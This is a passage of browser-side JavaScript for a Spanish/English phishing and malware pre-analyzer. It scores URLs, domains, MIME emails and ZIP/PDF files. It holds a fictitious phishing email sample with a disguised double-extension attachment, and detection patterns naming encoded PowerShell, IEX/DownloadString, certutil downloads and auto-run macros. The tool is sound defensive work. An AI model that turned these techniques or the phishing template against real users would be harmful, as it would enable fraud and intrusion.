/* SOC Lens · herramientas: analizador previo, sandbox de comandos y brechas de firewall.
   Todo se procesa en el navegador. Nada se ejecuta ni se envía a ningún servicio. */
(function () {
  'use strict';

  var D = window.SOC_HERR || { COMANDOS: [], FUENTES: [], BRECHAS: [] };
  var en = function () { return !!(window.isUiEn && window.isUiEn()); };
  var L = function (es, enText) { return en() ? enText : es; };
  var esc = function (s) { return String(s == null ? '' : s).replace(/[&<>"']/g, function (c) { return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]; }); };
  var $ = function (id) { return document.getElementById(id); };

  var NIVEL = {
    alto: { es: 'Riesgo alto', en: 'High risk', cls: 'crit' },
    medio: { es: 'Riesgo medio', en: 'Medium risk', cls: 'medio' },
    bajo: { es: 'Riesgo bajo', en: 'Low risk', cls: 'bajo' }
  };
  var SEV = {
    critico: { es: 'Crítico', en: 'Critical', cls: 'crit' },
    alto: { es: 'Alto', en: 'High', cls: 'alto' },
    medio: { es: 'Medio', en: 'Medium', cls: 'medio' }
  };
  function nivelDe(score) { return score >= 40 ? 'alto' : score >= 15 ? 'medio' : 'bajo'; }
  function tagNivel(n) { var x = NIVEL[n]; return '<span class="hv-badge ' + x.cls + '">' + esc(L(x.es, x.en)) + '</span>'; }
  function tagSev(s) { var x = SEV[s] || SEV.medio; return '<span class="hv-badge ' + x.cls + '">' + esc(L(x.es, x.en)) + '</span>'; }

  /* ================= 1. Analizador previo ================= */
  var MARCAS = ['paypal', 'microsoft', 'office', 'outlook', 'google', 'apple', 'netflix', 'amazon', 'dhl', 'facebook', 'instagram', 'whatsapp', 'bancolombia', 'santander', 'bbva', 'banesco', 'mercantil'];
  var TLD_RIESGO = ['zip', 'mov', 'top', 'xyz', 'click', 'country', 'gq', 'tk', 'ml', 'cf', 'ga', 'work', 'rest', 'quest', 'monster'];
  var ACORTADORES = ['bit.ly', 'tinyurl.com', 't.co', 'goo.gl', 'is.gd', 'ow.ly', 'cutt.ly', 'rb.gy', 'shorturl.at'];
  var EXT_EJEC = /\.(exe|scr|js|jse|vbs|vbe|hta|ps1|bat|cmd|lnk|iso|img|msi|dll|apk|com|pif|jar|docm|xlsm|pptm|zip|rar|7z)$/i;
  var EXT_DOBLE = /\.(pdf|docx?|xlsx?|pptx?|jpe?g|png|txt|rtf)\.(exe|scr|js|vbs|hta|bat|cmd|ps1|lnk|iso|img|com|pif|jar)$/i;
  var URGENCIA = /urgente|suspend|verifique su cuenta|verifique su identidad|confirme su identidad|vencid|act[uú]e ya|haga clic aqu[ií]|verify your account|confirm your identity|account (will be )?(suspended|closed|locked)|password (expires|expired)|invoice (overdue|past due)|act now|click here|unusual sign-?in/gi;

  function hallazgo(puntos, es, enText) { return { p: puntos, es: es, en: enText }; }

  /* Dominio registrable: las dos últimas etiquetas, salvo sufijos de dos niveles (p. ej. amazon.co.uk). */
  var SUFIJOS_DOBLES = ['co.uk','com.au','co.jp','co.kr','com.br','com.mx','co.in','com.ar','com.tr','co.nz','com.co','com.cn','co.za','com.pe','com.ve'];
  function raizRegistrable(partes) {
    var dos = partes.slice(-2).join('.');
    if (partes.length >= 3 && SUFIJOS_DOBLES.indexOf(dos) > -1) return partes.slice(-3).join('.');
    return dos;
  }
  function analizarUrl(texto) {
    var out = [], raw = String(texto || '').trim(), u;
    if (!raw) return { out: out, score: 0, host: '' };
    try { u = new URL(/^[a-z][a-z0-9+.-]*:/i.test(raw) ? raw : 'http://' + raw); } catch (e) {
      return { out: [hallazgo(10, 'No es una URL válida; revísala a mano.', 'Not a valid URL; review it by hand.')], score: 10, host: '' };
    }
    var host = u.hostname.toLowerCase(), partes = host.split('.'), raiz = raizRegistrable(partes), tld = partes[partes.length - 1];
    var path = (u.pathname || '') + (u.search || '');
    if (/^(javascript|data|file|vbscript):/i.test(u.protocol)) out.push(hallazgo(40, 'Esquema ' + u.protocol.replace(':', '') + ': ejecuta contenido directamente.', 'The ' + u.protocol.replace(':', '') + ': scheme runs content directly.'));
    if (u.protocol === 'http:') out.push(hallazgo(10, 'Sin HTTPS: el contenido puede alterarse en el camino.', 'No HTTPS: the content can be altered in transit.'));
    if (/^\d{1,3}(\.\d{1,3}){3}$/.test(host) || host.indexOf(':') > -1) out.push(hallazgo(25, 'El destino es una IP, no un nombre de dominio.', 'The destination is an IP address, not a domain name.'));
    if (host.indexOf('xn--') > -1) out.push(hallazgo(25, 'Dominio en punycode: puede imitar letras de otro dominio.', 'Punycode domain: it can imitate letters of another domain.'));
    if (/[^\x00-\x7f]/.test(u.hostname)) out.push(hallazgo(20, 'El nombre tiene caracteres no latinos.', 'The name contains non-Latin characters.'));
    if (u.username || raw.indexOf('@') > -1 && raw.indexOf('@') < raw.indexOf(host)) out.push(hallazgo(25, 'Contiene "@" antes del dominio: el usuario ve un nombre y se conecta a otro.', 'Contains "@" before the domain: the user sees one name and connects to another.'));
    if (partes.length > 4) out.push(hallazgo(10, 'Demasiados subdominios (' + partes.length + ').', 'Too many subdomains (' + partes.length + ').'));
    if (host.length > 60 || raw.length > 200) out.push(hallazgo(8, 'Dominio o enlace muy largos.', 'Very long domain or link.'));
    if (TLD_RIESGO.indexOf(tld) > -1) out.push(hallazgo(15, 'Extensión de dominio con mucho abuso (.' + tld + ').', 'Domain extension heavily abused (.' + tld + ').'));
    if (ACORTADORES.indexOf(raiz) > -1 || ACORTADORES.indexOf(host) > -1) out.push(hallazgo(12, 'Acortador de enlaces: no se ve el destino real.', 'Link shortener: the real destination is hidden.'));
    MARCAS.forEach(function (m) {
      if (host.indexOf(m) > -1 && raiz.indexOf(m + '.') !== 0 && (DUENOS[m] || []).indexOf(raiz) < 0) out.push(hallazgo(30, 'Menciona "' + m + '" pero el dominio real es ' + raiz + '.', 'Mentions "' + m + '" but the real domain is ' + raiz + '.'));
    });
    var pal = (path.match(/verif|login|signin|sign-in|account|cuenta|update|actualiz|secure|billing|password|contrase|factura|reset|confirm/gi) || []).length;
    if (pal) out.push(hallazgo(Math.min(12, pal * 4), 'La ruta pide acción de cuenta o credenciales (' + pal + ' términos).', 'The path asks for account or credential action (' + pal + ' terms).'));
    if (EXT_EJEC.test(u.pathname)) out.push(hallazgo(25, 'El enlace descarga un archivo ejecutable o comprimido.', 'The link downloads an executable or archive file.'));
    var score = out.reduce(function (a, x) { return a + x.p; }, 0);
    return { out: out, score: Math.min(100, score), host: host };
  }

  /* ---- Dominio o IP: analiza el nombre o la dirección sin abrir la URL ---- */
  var IP_PRIVADA = /^(10\.|127\.|0\.|169\.254\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.)/;
  var DDNS_TUNEL = ['duckdns.org', 'no-ip.org', 'no-ip.biz', 'ddns.net', 'hopto.org', 'zapto.org', 'servehttp.com', 'ngrok.io', 'ngrok-free.app', 'trycloudflare.com', 'serveo.net', 'localtunnel.me'];
  var HOSTING_GRATIS = ['pages.dev', 'workers.dev', 'netlify.app', 'web.app', 'firebaseapp.com', 'glitch.me', 'repl.co', '000webhostapp.com', 'herokuapp.com', 'github.io', 'weebly.com', 'wixsite.com', 'blogspot.com'];
  function aspectoGenerado(etiqueta) {
    /* Heurística: un nombre largo con muchos dígitos o una cadena larga sin vocales suele ser generado por software. */
    if (etiqueta.length < 10) return false;
    var digitos = (etiqueta.match(/\d/g) || []).length / etiqueta.length;
    return digitos >= 0.3 || /[bcdfghjklmnpqrstvwxyz]{5,}/i.test(etiqueta);
  }
  function analizarDominio(texto) {
    var out = [], raw = String(texto || '').trim();
    if (!raw) return { out: out, score: 0, host: '', tipo: '' };
    var host = raw;
    if (host.indexOf('://') > -1) { try { host = new URL(host).hostname; } catch (e) { host = host.replace(/^[a-z]+:\/\//i, ''); } }
    host = host.replace(/^[^@]*@/, '').split(/[\/?#]/)[0].replace(/:\d+$/, '').replace(/\.$/, '').toLowerCase();
    if (/^\d{1,3}(\.\d{1,3}){3}$/.test(host)) {
      if (IP_PRIVADA.test(host)) out.push(hallazgo(0, 'Dirección privada o local: normal dentro de una red, no es un sitio público.', 'Private or local address: normal inside a network, not a public site.'));
      else out.push(hallazgo(20, 'Dirección IP pública sin nombre de dominio: difícil de verificar y común en infraestructura de ataque.', 'Public IP address without a domain name: hard to verify and common in attack infrastructure.'));
      var score = out.reduce(function (a, x) { return a + x.p; }, 0);
      return { out: out, score: score, host: host, tipo: 'ip' };
    }
    if (host.indexOf(':') > -1) {
      out.push(hallazgo(20, 'Dirección IPv6 directa: sin nombre de dominio.', 'Direct IPv6 address: no domain name.'));
      return { out: out, score: 20, host: host, tipo: 'ip' };
    }
    if (!/^[^\s.]+(\.[^\s.]+)+$/.test(host)) {
      return { out: [hallazgo(10, 'No parece un nombre de dominio válido; revísalo a mano.', 'Does not look like a valid domain name; check it by hand.')], score: 10, host: host, tipo: 'dominio' };
    }
    var partes = host.split('.'), raiz = raizRegistrable(partes), tld = partes[partes.length - 1], etiqueta = raiz.split('.')[0];
    if (host.indexOf('xn--') > -1) out.push(hallazgo(25, 'Dominio en punycode: puede imitar letras de otro dominio.', 'Punycode domain: it can imitate letters of another domain.'));
    if (/[^\x00-\x7f]/.test(host)) out.push(hallazgo(20, 'El nombre tiene caracteres no latinos.', 'The name contains non-Latin characters.'));
    if (partes.length > 4) out.push(hallazgo(10, 'Demasiados subdominios (' + partes.length + ').', 'Too many subdomains (' + partes.length + ').'));
    if ((etiqueta.match(/-/g) || []).length >= 3) out.push(hallazgo(8, 'Nombre con varios guiones: patrón típico de dominios de imitación.', 'Name with several hyphens: typical of look-alike domains.'));
    if (TLD_RIESGO.indexOf(tld) > -1) out.push(hallazgo(15, 'Extensión de dominio con mucho abuso (.' + tld + ').', 'Domain extension heavily abused (.' + tld + ').'));
    if (DDNS_TUNEL.indexOf(raiz) > -1) out.push(hallazgo(15, 'Servicio de DNS dinámico o túnel: cualquiera puede crear un nombre en él.', 'Dynamic DNS or tunnel service: anyone can create a name on it.'));
    else if (HOSTING_GRATIS.indexOf(raiz) > -1) out.push(hallazgo(8, 'Hospedaje gratuito o público: el sitio puede no pertenecer a una organización verificada.', 'Free or public hosting: the site may not belong to a verified organization.'));
    if (ACORTADORES.indexOf(raiz) > -1 || ACORTADORES.indexOf(host) > -1) out.push(hallazgo(12, 'Acortador de enlaces: no se ve el destino real.', 'Link shortener: the real destination is hidden.'));
    if (aspectoGenerado(etiqueta)) out.push(hallazgo(15, 'El nombre tiene aspecto generado por software (muchos dígitos o consonantes seguidas).', 'The name looks machine-generated (many digits or consonants in a row).'));
    MARCAS.forEach(function (m) {
      if (host.indexOf(m) > -1 && raiz.indexOf(m + '.') !== 0 && (DUENOS[m] || []).indexOf(raiz) < 0) out.push(hallazgo(30, 'Menciona "' + m + '" pero el dominio real es ' + raiz + '.', 'Mentions "' + m + '" but the real domain is ' + raiz + '.'));
    });
    var score = out.reduce(function (a, x) { return a + x.p; }, 0);
    return { out: out, score: Math.min(100, score), host: host, tipo: 'dominio', raiz: raiz };
  }

  /* ---- Correo: MIME (multipart anidado, base64, quoted-printable, encabezados codificados) ---- */
  /* Ejemplo de correo de phishing (ficticio) para probar el analizador con un clic. */
  var EJEMPLO_CORREO = [
    'From: Soporte Banco <alerta@banco-seguro.example>',
    'Reply-To: cobros@otro-dominio.example',
    'Subject: URGENTE: verifique su cuenta hoy',
    'Authentication-Results: mx.example; spf=fail; dkim=none; dmarc=fail',
    'Content-Type: multipart/mixed; boundary="ZZ"',
    '',
    '--ZZ',
    'Content-Type: text/html; charset=utf-8',
    'Content-Transfer-Encoding: quoted-printable',
    '',
    '<p>Haga clic aqu=C3=AD: <a href=3D"http://203.0.113.9/login">www.banco-seguro.example</a></p>',
    '--ZZ',
    'Content-Type: application/octet-stream; name="factura.pdf.exe"',
    'Content-Disposition: attachment; filename="factura.pdf.exe"',
    'Content-Transfer-Encoding: base64',
    '',
    'TVqQAAMAAAAEAAAA',
    '--ZZ--'
  ].join('\n');

  var DUENOS = {
    google: ['googleapis.com', 'gstatic.com', 'googleusercontent.com', 'gmail.com', 'youtube.com', 'googlemail.com'],
    microsoft: ['microsoftonline.com', 'live.com', 'office365.com', 'msftauth.net', 'azure.com', 'windows.net', 'sharepoint.com', 'msecnd.net', 'microsoft.com'],
    office: ['office365.com', 'office.net', 'microsoft.com', 'office.com'],
    outlook: ['live.com', 'office.com', 'office365.com'],
    apple: ['icloud.com', 'mzstatic.com'],
    amazon: ['amazonaws.com', 'amazon.com', 'awsstatic.com'],
    facebook: ['fbcdn.net', 'facebook.net', 'fb.com', 'meta.com'],
    instagram: ['cdninstagram.com'],
    whatsapp: ['whatsapp.net']
  };

  function bytesDeTexto(s) { return new TextEncoder().encode(s); }
  function utf8(bytes) { try { return new TextDecoder('utf-8', { fatal: true }).decode(bytes); } catch (e) { return new TextDecoder('latin1').decode(bytes); } }

  function decodificarQP(s) {
    var limpio = String(s).replace(/=\r?\n/g, '');
    var partes = limpio.split(/(=[0-9A-Fa-f]{2})/), out = [];
    partes.forEach(function (t) {
      if (/^=[0-9A-Fa-f]{2}$/.test(t)) out.push(parseInt(t.slice(1), 16));
      else if (t) { var b = bytesDeTexto(t); for (var k = 0; k < b.length; k++) out.push(b[k]); }
    });
    return utf8(new Uint8Array(out));
  }
  function decodificarB64(s) {
    try {
      var bin = atob(String(s).replace(/[^A-Za-z0-9+\/=]/g, '')), bytes = new Uint8Array(bin.length);
      for (var i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
      return utf8(bytes);
    } catch (e) { return ''; }
  }
  function decodificarCuerpo(cuerpo, cte) {
    if (cte === 'quoted-printable') return decodificarQP(cuerpo);
    if (cte === 'base64') return decodificarB64(cuerpo);
    return cuerpo;
  }
  /* Palabras codificadas de cabeceras: =?utf-8?Q?...?= y =?utf-8?B?...?= */
  function decodificarPalabras(s) {
    return String(s || '').replace(/=\?([^?]+)\?([QqBb])\?([^?]*)\?=/g, function (_, cs, modo, dato) {
      if (/^[Bb]$/.test(modo)) return decodificarB64(dato);
      return decodificarQP(dato.replace(/_/g, ' '));
    });
  }

  function parseCabeceras(bloque) {
    var h = {}, recibidos = 0, ultima = null;
    String(bloque).split('\n').forEach(function (ln) {
      if (/^[ \t]/.test(ln) && ultima) { h[ultima] += ' ' + ln.trim(); return; }
      var m = ln.match(/^([A-Za-z0-9-]+):\s*(.*)$/);
      if (!m) return;
      ultima = m[1].toLowerCase();
      if (ultima === 'received') recibidos++;
      if (h[ultima] === undefined) h[ultima] = m[2];
    });
    h.__recibidos = recibidos;
    return h;
  }

  /* Devuelve { h: cabeceras del mensaje, partes: hojas { tipo, cte, disp, nombre, texto } }. */
  function parseMime(raw, profundidad) {
    var txt = String(raw == null ? '' : raw).replace(/\r\n/g, '\n');
    var i = txt.indexOf('\n\n');
    var cab = i > -1 ? txt.slice(0, i) : txt, cuerpo = i > -1 ? txt.slice(i + 2) : '';
    var h = parseCabeceras(cab);
    var ct = h['content-type'] || 'text/plain';
    var tipo = ct.split(';')[0].trim().toLowerCase();
    var hojas = [];
    if (tipo.indexOf('multipart/') === 0 && profundidad < 8) {
      var mb = ct.match(/boundary\s*=\s*"?([^";\s]+)"?/i);
      if (mb) {
        var partes = cuerpo.split('--' + mb[1]);
        for (var p = 1; p < partes.length; p++) {
          var pieza = partes[p];
          if (pieza.indexOf('--') === 0) break;
          pieza = pieza.replace(/^[ \t]*\n/, '');
          hojas = hojas.concat(parseMime(pieza, profundidad + 1).partes);
        }
        return { h: h, partes: hojas };
      }
    }
    var cte = String(h['content-transfer-encoding'] || '7bit').trim().toLowerCase();
    var disp = h['content-disposition'] || '';
    var nom = (disp.match(/filename\*?\s*=\s*"?([^";]+)"?/i) || [])[1] || (ct.match(/name\*?\s*=\s*"?([^";]+)"?/i) || [])[1] || '';
    hojas.push({ tipo: tipo || 'text/plain', cte: cte, disp: /attachment/i.test(disp), nombre: decodificarPalabras(nom.trim()), texto: decodificarCuerpo(cuerpo, cte) });
    return { h: h, partes: hojas };
  }

  function dominioDe(s) { var m = String(s || '').match(/@([A-Za-z0-9.-]+)/); return m ? m[1].toLowerCase() : ''; }
  function raizDe(d) { return d ? raizRegistrable(d.split('.')) : ''; }

  function analizarCorreo(raw) {
    var m = parseMime(raw, 0), h = m.h, hojas = m.partes, out = [];
    var from = dominioDe(h['from']), reply = dominioDe(h['reply-to']), ret = dominioDe(h['return-path']);
    if (!h['from']) out.push(hallazgo(10, 'No hay cabecera From: el mensaje está incompleto.', 'There is no From header: the message is incomplete.'));
    if (from && reply && raizDe(from) !== raizDe(reply)) out.push(hallazgo(25, 'Las respuestas van a ' + reply + ', no a ' + from + '.', 'Replies go to ' + reply + ', not to ' + from + '.'));
    if (from && ret && raizDe(from) !== raizDe(ret) && !/amazonses\.com$|sendgrid\.net$|mailchimp\.com$|emailoctopus\.com$|mailgun\.org$/i.test(ret)) out.push(hallazgo(15, 'El remitente técnico (' + ret + ') no coincide con From.', 'The technical sender (' + ret + ') does not match From.'));
    var ar = String(h['authentication-results'] || '');
    if (ar) {
      if (/spf=(fail|softfail)/i.test(ar)) out.push(hallazgo(20, 'SPF falla: el servidor que envía no está autorizado para el dominio.', 'SPF fails: the sending server is not authorized for the domain.'));
      if (/dkim=fail/i.test(ar)) out.push(hallazgo(20, 'DKIM falla: la firma no coincide, el mensaje pudo alterarse.', 'DKIM fails: the signature does not match, the message may have been altered.'));
      if (/dmarc=fail/i.test(ar)) out.push(hallazgo(20, 'DMARC falla: el dominio no respalda este correo.', 'DMARC fails: the domain does not back this message.'));
    } else {
      out.push(hallazgo(8, 'No hay resultados de autenticación (SPF, DKIM, DMARC).', 'No authentication results (SPF, DKIM, DMARC).'));
    }
    if (h.__recibidos > 12) out.push(hallazgo(5, 'Muchos saltos de servidor (' + h.__recibidos + ').', 'Many server hops (' + h.__recibidos + ').'));

    var textoPlano = hojas.filter(function (x) { return x.tipo === 'text/plain'; }).map(function (x) { return x.texto; }).join('\n');
    var html = hojas.filter(function (x) { return x.tipo === 'text/html'; }).map(function (x) { return x.texto; }).join('\n');
    var visible = (textoPlano + '\n' + html.replace(/<style[\s\S]*?<\/style>/gi, ' ').replace(/<[^>]+>/g, ' '));

    var enlaces = [], re = /<a\s[^>]*href=["']([^"']+)["'][^>]*>([\s\S]*?)<\/a>/gi, mm;
    while ((mm = re.exec(html))) {
      var destino = mm[1], texto = mm[2].replace(/<[^>]+>/g, ' ').trim();
      var dd = (destino.match(/^[a-z]+:\/\/([^\/:?#]+)/i) || [])[1] || '', dv = (texto.match(/([a-z0-9-]+\.)+[a-z]{2,}/i) || [])[0] || '';
      if (dv && dd && raizDe(dv.toLowerCase()) !== raizDe(dd.toLowerCase())) out.push(hallazgo(30, 'El texto del enlace muestra "' + dv + '" pero lleva a ' + dd + '.', 'The link text shows "' + dv + '" but goes to ' + dd + '.'));
      enlaces.push(destino);
    }
    var sueltos = ((textoPlano + ' ' + html).match(/https?:\/\/[^\s"'<>)]+/gi) || []).map(function (u) { return u.replace(/[.,;]+$/, ''); });
    var todos = enlaces.concat(sueltos).filter(function (x, i, a) { return a.indexOf(x) === i; });
    todos.slice(0, 25).forEach(function (u) {
      var r = analizarUrl(u);
      if (r.score >= 30) out.push(hallazgo(0, 'Enlace sospechoso (riesgo ' + r.score + '): ' + u.slice(0, 120), 'Suspicious link (risk ' + r.score + '): ' + u.slice(0, 120)));
    });

    var adjuntos = [];
    hojas.forEach(function (x) {
      if (x.nombre) adjuntos.push(x.nombre);
      else if (x.disp) adjuntos.push(L('(sin nombre)', '(no name)'));
    });
    adjuntos = adjuntos.filter(function (x, i, a) { return a.indexOf(x) === i; });
    adjuntos.forEach(function (n) {
      if (EXT_DOBLE.test(n)) out.push(hallazgo(40, 'Adjunto con doble extensión: "' + n + '" (parece documento y es ejecutable).', 'Attachment with a double extension: "' + n + '" (looks like a document, is executable).'));
      else if (EXT_EJEC.test(n)) out.push(hallazgo(30, 'Adjunto ejecutable o comprimido: "' + n + '".', 'Executable or archived attachment: "' + n + '".'));
      else if (/\.(docm|xlsm|pptm)$/i.test(n)) out.push(hallazgo(20, 'Adjunto con macros: "' + n + '".', 'Attachment with macros: "' + n + '".'));
    });

    var asunto = decodificarPalabras(h['subject'] || '');
    var textoU = (asunto + ' ' + visible).match(URGENCIA) || [];
    var distintas = textoU.map(function (x) { return x.toLowerCase(); }).filter(function (x, i, a) { return a.indexOf(x) === i; });
    if (distintas.length) out.push(hallazgo(Math.min(25, distintas.length * 10), 'Lenguaje de urgencia o de cuenta: ' + distintas.slice(0, 4).join(', ') + '.', 'Urgency or account language: ' + distintas.slice(0, 4).join(', ') + '.'));
    var score = Math.min(100, out.reduce(function (a, x) { return a + x.p; }, 0));
    return { out: out, score: score, asunto: asunto, de: decodificarPalabras(h['from'] || ''), enlaces: todos.length, adjuntos: adjuntos };
  }

  var PATRONES_TEXTO = [
    [/AutoOpen|Document_Open|Workbook_Open|Auto_Open/, 25, 'Macro que se ejecuta al abrir el documento.', 'Macro that runs when the document opens.'],
    [/WScript\.Shell|CreateObject\(\s*["']Shell/i, 20, 'Llama a un intérprete de comandos desde un script.', 'Calls a command interpreter from a script.'],
    [/powershell[^\n]{0,80}-(e|ec|enc|encodedcommand)\s/i, 30, 'PowerShell con comando codificado.', 'PowerShell with an encoded command.'],
    [/\bIEX\b|DownloadString|Invoke-Expression/, 25, 'Descarga y ejecución de código en PowerShell.', 'PowerShell download and execution of code.'],
    [/\/JavaScript|\/OpenAction|\/Launch\b|\/EmbeddedFile/, 25, 'PDF con acciones o contenido embebido.', 'PDF with actions or embedded content.'],
    [/certutil[^\n]{0,40}-urlcache/i, 25, 'certutil usado para descargar archivos.', 'certutil used to download files.'],
    [/base64/i, 5, 'Contenido codificado en base64.', 'Base64-encoded content.']
  ];
  var MAGIA = [
    [[0x4d, 0x5a], 'Ejecutable de Windows (PE)', 'Windows executable (PE)', 'exe'],
    [[0x7f, 0x45, 0x4c, 0x46], 'Ejecutable de Linux (ELF)', 'Linux executable (ELF)', 'elf'],
    [[0xcf, 0xfa, 0xed, 0xfe], 'Ejecutable de macOS (Mach-O)', 'macOS executable (Mach-O)', 'macho'],
    [[0xce, 0xfa, 0xed, 0xfe], 'Ejecutable de macOS (Mach-O)', 'macOS executable (Mach-O)', 'macho'],
    [[0x25, 0x50, 0x44, 0x46], 'PDF', 'PDF', 'pdf'],
    [[0x50, 0x4b, 0x03, 0x04], 'Contenedor ZIP (incluye Office moderno)', 'ZIP container (includes modern Office)', 'zip'],
    [[0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1], 'Office antiguo (OLE, puede tener macros)', 'Legacy Office (OLE, may contain macros)', 'ole'],
    [[0x23, 0x21], 'Script con shebang', 'Script with shebang', 'script']
  ];
  function magia(bytes) {
    for (var i = 0; i < MAGIA.length; i++) {
      var sig = MAGIA[i][0], ok = true;
      for (var j = 0; j < sig.length; j++) { if (bytes[j] !== sig[j]) { ok = false; break; } }
      if (ok) return { es: MAGIA[i][1], en: MAGIA[i][2], k: MAGIA[i][3] };
    }
    return { es: 'Texto o formato no reconocido', en: 'Text or unrecognized format', k: 'otro' };
  }
  function hex(buf) { return Array.prototype.map.call(new Uint8Array(buf), function (b) { return ('0' + b.toString(16)).slice(-2); }).join(''); }

  /* ---- Archivos: lectura en bloques, ZIP por directorio central, PDF y ZIP con contenido descomprimido ---- */
  var LIMITE_DESCOMP = 16 * 1024 * 1024;
  var LIMITE_ESCANEO = 8 * 1024 * 1024;

  function textoDeBytes(bytes, ini, fin) {
    var out = [], paso = 8192;
    for (var i = ini; i < fin; i += paso) out.push(String.fromCharCode.apply(null, bytes.subarray(i, Math.min(fin, i + paso))));
    return out.join('');
  }
  function agregar(lista, valor, max) { if (lista.indexOf(valor) < 0 && lista.length < max) lista.push(valor); }

  /* Busca patrones de riesgo y direcciones en un texto y acumula el resultado en acc. */
  function escanear(t, acc) {
    PATRONES_TEXTO.forEach(function (p) {
      if (p[0].test(t) && !acc.out.some(function (x) { return x.es === p[2]; })) acc.out.push(hallazgo(p[1], p[2], p[3]));
    });
    (t.match(/https?:\/\/[^\s"'<>\x00-\x1f]{4,200}/gi) || []).forEach(function (u) { agregar(acc.urls, u, 50); });
    (t.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) || []).forEach(function (ip) { agregar(acc.ips, ip, 50); });
  }

  /* Descomprime con la API nativa del navegador. Devuelve null si no está disponible o falla. */
  function descomprimir(bytes, formato) {
    if (typeof DecompressionStream === 'undefined') return Promise.resolve(null);
    try {
      var cs = new DecompressionStream(formato), w = cs.writable.getWriter(), rd = cs.readable.getReader(), partes = [], total = 0;
      w.write(bytes).catch(function () {});
      w.close().catch(function () {});
      var leer = function () {
        return rd.read().then(function (r) {
          if (r.done) return;
          total += r.value.length;
          if (total > LIMITE_DESCOMP) { rd.cancel().catch(function () {}); throw new Error('limite'); }
          partes.push(r.value);
          return leer();
        });
      };
      return leer().then(function () {
        var salida = new Uint8Array(total), pos = 0;
        partes.forEach(function (p) { salida.set(p, pos); pos += p.length; });
        return salida;
      }).catch(function () { return null; });
    } catch (e) { return Promise.resolve(null); }
  }

  /* Lee el directorio central del ZIP (fuente fiable de nombres y tamaños). */
  function leerZip(bytes) {
    var dv = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength), n = bytes.length, fin = -1;
    for (var i = n - 22; i >= Math.max(0, n - 65557); i--) { if (dv.getUint32(i, true) === 0x06054b50) { fin = i; break; } }
    if (fin < 0) return null;
    var cont = dv.getUint16(fin + 10, true), p = dv.getUint32(fin + 16, true), ents = [];
    for (var k = 0; k < cont && k < 1000 && p + 46 <= n; k++) {
      if (dv.getUint32(p, true) !== 0x02014b50) break;
      var nl = dv.getUint16(p + 28, true), el = dv.getUint16(p + 30, true), cl = dv.getUint16(p + 32, true);
      ents.push({
        nombre: utf8(bytes.subarray(p + 46, p + 46 + nl)),
        metodo: dv.getUint16(p + 10, true),
        csz: dv.getUint32(p + 20, true),
        usz: dv.getUint32(p + 24, true),
        loc: dv.getUint32(p + 42, true)
      });
      p += 46 + nl + el + cl;
    }
    return ents;
  }
  function datosEntrada(bytes, e) {
    var dv = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
    if (e.loc + 30 > bytes.length || dv.getUint32(e.loc, true) !== 0x04034b50) return null;
    var ini = e.loc + 30 + dv.getUint16(e.loc + 26, true) + dv.getUint16(e.loc + 28, true);
    if (ini + e.csz > bytes.length) return null;
    return bytes.subarray(ini, ini + e.csz);
  }

  function analizarZip(bytes, acc) {
    var ents = leerZip(bytes);
    if (!ents) { acc.out.push(hallazgo(10, 'ZIP sin directorio central legible: contenido dañado o poco común.', 'ZIP without a readable central directory: damaged or unusual content.')); return Promise.resolve(); }
    ents.forEach(function (e) {
      if (/vbaProject\.bin$/i.test(e.nombre)) acc.out.push(hallazgo(30, 'Incluye macros VBA (vbaProject.bin).', 'Includes VBA macros (vbaProject.bin).'));
      if (/\.(exe|js|jse|vbs|scr|lnk|ps1|hta|bat|cmd|dll)$/i.test(e.nombre)) acc.out.push(hallazgo(35, 'Dentro del archivo hay un ejecutable o script: ' + e.nombre, 'The archive contains an executable or script: ' + e.nombre));
      if (/externalLinks/i.test(e.nombre)) acc.out.push(hallazgo(10, 'Enlaces externos dentro del documento.', 'External links inside the document.'));
    });
    var interes = ents.filter(function (e) { return /\.(xml|rels|vml|bin|vba)$/i.test(e.nombre) || /vbaProject/i.test(e.nombre); }).slice(0, 80);
    return Promise.all(interes.map(function (e) {
      var datos = datosEntrada(bytes, e);
      if (!datos) return null;
      if (e.metodo === 0) { escanear(textoDeBytes(datos, 0, datos.length), acc); return null; }
      if (e.metodo !== 8) return null;
      return descomprimir(datos, 'deflate-raw').then(function (d) { if (d) escanear(textoDeBytes(d, 0, d.length), acc); });
    }));
  }

  /* Los objetos de PDF con FlateDecode se descomprimen y se escanean (ahí suelen estar acciones y enlaces). */
  /* Los objetos de PDF con FlateDecode se descomprimen y se escanean (ahí suelen estar acciones y enlaces).
     El fin del flujo se toma de /Length; si no cuadra, se prueban los cortes posibles antes de endstream. */
  function analizarPdf(bytes, acc) {
    var t = textoDeBytes(bytes, 0, bytes.length), re = /(\d+)\s+\d+\s+obj\s*<<([\s\S]*?)>>\s*stream\r?\n/g, m, tareas = [], n = 0;
    while ((m = re.exec(t)) && n < 200) {
      n++;
      if (!/FlateDecode/.test(m[2])) continue;
      var ini = m.index + m[0].length, fin = t.indexOf('endstream', ini);
      if (fin < 0) continue;
      var candidatos = [], lm = m[2].match(/\/Length\s+(\d+)(?!\s+\d+\s+R)/);
      if (lm && ini + parseInt(lm[1], 10) <= fin) candidatos.push(ini + parseInt(lm[1], 10));
      candidatos.push(fin);
      if (fin - 1 >= ini && /[\r\n]/.test(t.charAt(fin - 1))) candidatos.push(fin - 1);
      if (fin - 2 >= ini && /[\r\n]/.test(t.charAt(fin - 2))) candidatos.push(fin - 2);
      var sub = null;
      candidatos = candidatos.filter(function (x, i, arr) { return arr.indexOf(x) === i; });
      tareas.push(probar(candidatos, 0, ini));
    }
    function probar(lista, k, ini) {
      if (k >= lista.length) return Promise.resolve();
      return descomprimir(bytes.subarray(ini, Math.min(lista[k], ini + 5 * 1024 * 1024)), 'deflate').then(function (d) {
        if (d) { escanear(textoDeBytes(d, 0, d.length), acc); return; }
        return probar(lista, k + 1, ini);
      });
    }
    return Promise.all(tareas);
  }

  function analizarArchivo(buf, nombre) {
    var bytes = new Uint8Array(buf), acc = { out: [], urls: [], ips: [] };
    var m = magia(bytes), ext = (nombre.split('.').pop() || '').toLowerCase();
